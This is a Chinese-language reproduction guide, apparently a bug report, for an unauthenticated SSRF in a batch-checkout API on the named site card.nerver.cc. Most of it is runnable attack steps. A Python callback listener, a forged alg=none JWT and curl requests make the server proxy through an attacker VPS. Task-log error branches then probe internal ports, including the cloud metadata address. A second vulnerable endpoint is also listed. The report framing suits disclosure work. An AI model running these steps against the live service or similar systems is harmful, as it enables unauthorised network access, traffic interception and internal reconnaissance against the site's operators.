# card.nerver.cc 批量结算接口的代理池参数 → 服务端出站 SSRF（实收回连）

## 一句话结论
`POST /api/standalone-flow/quick-checkout-batch` **无需任何登录态**，请求体里 `checkout_proxy_pool` / `promo_proxy_pool` / `bind_proxy_pool` 数组中的任意 `ip:port` 会被服务端直接当作**上游 HTTP 代理**去访问 `chatgpt.com`。实测目标源站主动连回验证者自建监听并发 `CONNECT chatgpt.com:443 HTTP/1.1`，构成可复现的服务端请求伪造；同一原语借助任务错误分支还能做受限内网端口探测。

## 前置条件
- 目标 `https://card.nerver.cc` 公网可达（HTTP/2）。
- 零账号、零 Cookie、零 Authorization、零 Token。
- 一台**公网可达**的监听机（VPS），安全组/防火墙放行所选 TCP 端口（本次用 18443；用 80/443 更省事，但注意本机已有 web 服务会占用）。
- 一枚**形状合法**的 `access_token`：服务端只从 JWT payload 取 `chatgpt_account_id`，**不验签**，可用 `alg=none` 自签（与同站指纹接口同一套缺陷，见 kb#27591）。
- 全程 `curl --noproxy '*'` **直连**。走平台/本机代理会改写响应或直接 TLS 失败，是本案最常见的假阴性来源。

## 步骤 0：起监听（必须先起，记录对端 IP 与首包）
```python
# listen.py <port>
import socket, threading, time, sys
port = int(sys.argv[1]) if len(sys.argv) > 1 else 18443
srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(('0.0.0.0', port)); srv.listen(50)
print(f'listening 0.0.0.0:{port}', flush=True)
def h(c, a):
    c.settimeout(10)
    try: data = c.recv(4096)
    except Exception: data = b''
    print(f'[{time.strftime("%H:%M:%S")}] CONN {a[0]}:{a[1]} first={data[:160]!r}', flush=True)
    c.close()
while True:
    c, a = srv.accept()
    threading.Thread(target=h, args=(c, a), daemon=True).start()
```
```bash
python3 listen.py 18443 | tee catch_18443.log
```
判读要点：**记下对端 IP**——它必须等于目标源站出口 IP，而不是你自己的出口 IP；首包决定目标把该地址当什么协议用（HTTP 代理 → `CONNECT ...`；https 代理 → TLS ClientHello 字节流）。

## 步骤 1：离线构造 alg=none JWT
```bash
python3 - <<'PY'
import base64, json
def b64(o):
    return base64.urlsafe_b64encode(json.dumps(o, separators=(',', ':')).encode()).rstrip(b'=').decode()
header  = {"alg": "none", "typ": "JWT"}
payload = {"chatgpt_account_id": "aaaaaaaa-1111-2222-3333-444444444444",   # 任意 UUID
           "https://api.openai.com/profile": {"email": "probe@example.com"},
           "exp": 4102444800}
print(b64(header) + "." + b64(payload) + ".")   # 结尾必须保留空签名段
PY
```
存成 `TOK`。

## 步骤 2：提交批量结算任务（主请求）
```bash
curl -sS -k --noproxy '*' -X POST 'https://card.nerver.cc/api/standalone-flow/quick-checkout-batch' \
  -H 'Content-Type: application/json' --data @- <<JSON
{"start_delay_ms":0,
 "tasks":[{"client_id":"proof18443",
           "payload":{"access_token":"$TOK",
                      "flow_mode":"link_only",
                      "plan":"plus",
                      "checkout_proxy_pool":["<你的VPS_IP>:18443"],
                      "promo_proxy_pool":["<你的VPS_IP>:18443"]}}]}
JSON
```
期望：`HTTP/2 200` + `{"ok":true,"start_group":"<32位hex>","items":[{"client_id":"proof18443","task_id":"<32位hex>"}]}`。
**注意**：200 只代表入队成功，不等于 SSRF 成立，必须做步骤 3/4。

## 步骤 3：轮询任务状态，读服务端自述的出口地址
```bash
curl -sS -k --noproxy '*' 'https://card.nerver.cc/api/standalone-flow/task/<task_id>'
```
判据（关键，能直接看到服务端把哪个地址当出口）：
- `task.status` 为 `error`，`error` 为「代理 TLS 握手失败，请检查代理协议、地址、端口和有效期。」——说明请求真的走到了"用这个代理出站"的分支；
- `task.logs` 中出现 `[阶段1/2] 建单出口(PH)：https://<你的VPS_IP>:18443`（或 `http://`，scheme 由服务端自行拼装，**不要因为多/少一个 s 就判失败**）；
- 若 logs 里根本没有这个地址 → 该轮无效，重来。

## 步骤 4：判据三件套（缺一不可）
| # | 观测 | 说明 |
|---|---|---|
| 1 | 步骤 2 返回 200 且 `items[].task_id` 有效 | 接口零鉴权受理，客户端代理地址进入执行链 |
| 2 | 监听日志出现 `CONN <目标源站出口IP>:<随机高端口>` 且首包为 `CONNECT chatgpt.com:443 HTTP/1.1` | **决定性证据**：目标服务端主动回连并按其代理语义发起出站 |
| 3 | 步骤 3 的 task logs 打印 `[阶段1/2] 建单出口(PH)：<你指定的地址>` | 服务端自述出口与监听侧回连互为印证，排除"别人碰巧扫我" |

补充交叉证据：若监听机同一台还跑 nginx，`access.log` 里会同步落一条 `"CONNECT chatgpt.com:443 HTTP/1.1" 400`，可作为第二份独立日志。

## 步骤 5（可选）：当内网端口探测 oracle 用
把代理参数换成目标内网地址，用同一 `client_id` 重建任务，然后看 task logs 的 `warmup` / error 分支：
| 目标 | 实测 logs 特征 | 含义 |
|---|---|---|
| `172.17.0.1:12345`（关闭端口） | `warmup 跳过：ConnectionError` | TCP 层不可达 → 端口关闭/被拒 |
| `172.17.0.1:8000`（有服务） | `warmup 跳过：SSLError` + `代理连接失败` | 端口有服务、但不是可用的 HTTP 代理 |
| `169.254.169.254:80` | `请求超时` | 被丢包/过滤（元数据面未直接打通） |

三态来自不同异常类型，**必须同轮做对照**（关闭端口 / 开放端口 / 过滤地址各一发），单发结论不可用。

## 判据速查（阳性 / 证伪）
| 观测 | 结论 |
|---|---|
| 监听收到源站 IP 的 `CONNECT chatgpt.com:443` + task logs 打印同一出口地址 | SSRF 成立 |
| 接口 200 但监听无任何回连、logs 无出口地址 | **不成立**（可能只是入队/参数被丢弃） |
| 回连来源 IP 是你自己或代理节点 | 无效，说明是本地代理/中间层在连，不是目标出站 |
| 只有 200、没有 task_id | 未真正建任务，按失败处理 |
| 指定地址换成 `127.0.0.1:9` 仍能建任务但无区分度 | 说明只有"接受参数"，不能证明出站 |

## 常见失败原因（排查顺序）
1. **监听不可从公网到达**：bind 成 `127.0.0.1`、云安全组未放行、NAT 未映射 → 目标连不上，日志两空。先用别家公网机器 `nc -vz` 自测。
2. **走了代理**：本机/平台 HTTP 代理会改写出站，导致 000 / TLS EOF / 代理错误页 → 一律 `--noproxy '*'`，python 用 `trust_env=False` / `ProxyHandler({})`。
3. **JWT 拼错**：必须三段（两个点）、urlsafe 无 padding、payload 里必须有 `chatgpt_account_id`；缺字段会被直接拒。
4. **scheme 误判**：body 写 `ip:port`，服务端日志可能显示 `https://ip:port`（默认 https）——这是服务端自行拼的，不要据此认为参数没生效；判据看 logs 里的地址本身。
5. **只发请求不轮询**：batch 200 是异步入队，必须再打 `GET /api/standalone-flow/task/{id}`。
6. **监听端口被本机 web 服务占用**：80/443 上已有服务时，看到的可能是自己的 nginx 日志而非目标回连——核对对端 IP，或换 18443 这类高位端口。
7. **重复请求被复用**：同一 `client_id` 可能命中已有任务，换随机 client_id 再发。

## 同族入口（同一参数族，可一并验证）
- `POST /api/card-bind/session`：空体返回 `{"ok":false,"error":"missing AT"}`；补 `access_token` + `plan` + `bind_proxy_pool` 后同样进入真实出站，是同一缺陷的第二入口。
- `/api/standalone-flow/task/{id}` 的 id 为 32 位 hex 且**不可枚举**（随机抽样恒 `task not found`），只能用于复查自己创建的任务，不要把它当信息泄露面。

## 影响与边界（汇报口径）
- 成立：攻击者可指定任意地址作为目标服务端的出站代理，从而（a）让目标流量经过自己可控的代理，具备观察/篡改目标访问 `chatgpt.com` 的条件；（b）以错误分支做内网 IP:PORT 存活探测；（c）向任意公网地址制造来自目标源站的连接（可被用于反打/嫁祸）。
- 未成立：无响应体回显（属盲 SSRF，仅有异常类型差异），未取得后台管理权限、未读取数据库、未获得兑换凭证。因此按 **high** 报，不要升级为 critical。
- 验证纪律：只在自己可控的监听地址与本地/容器网段上做探测，不踩第三方基础设施；端口探测只打内网私网段与云元数据地址各一发即止。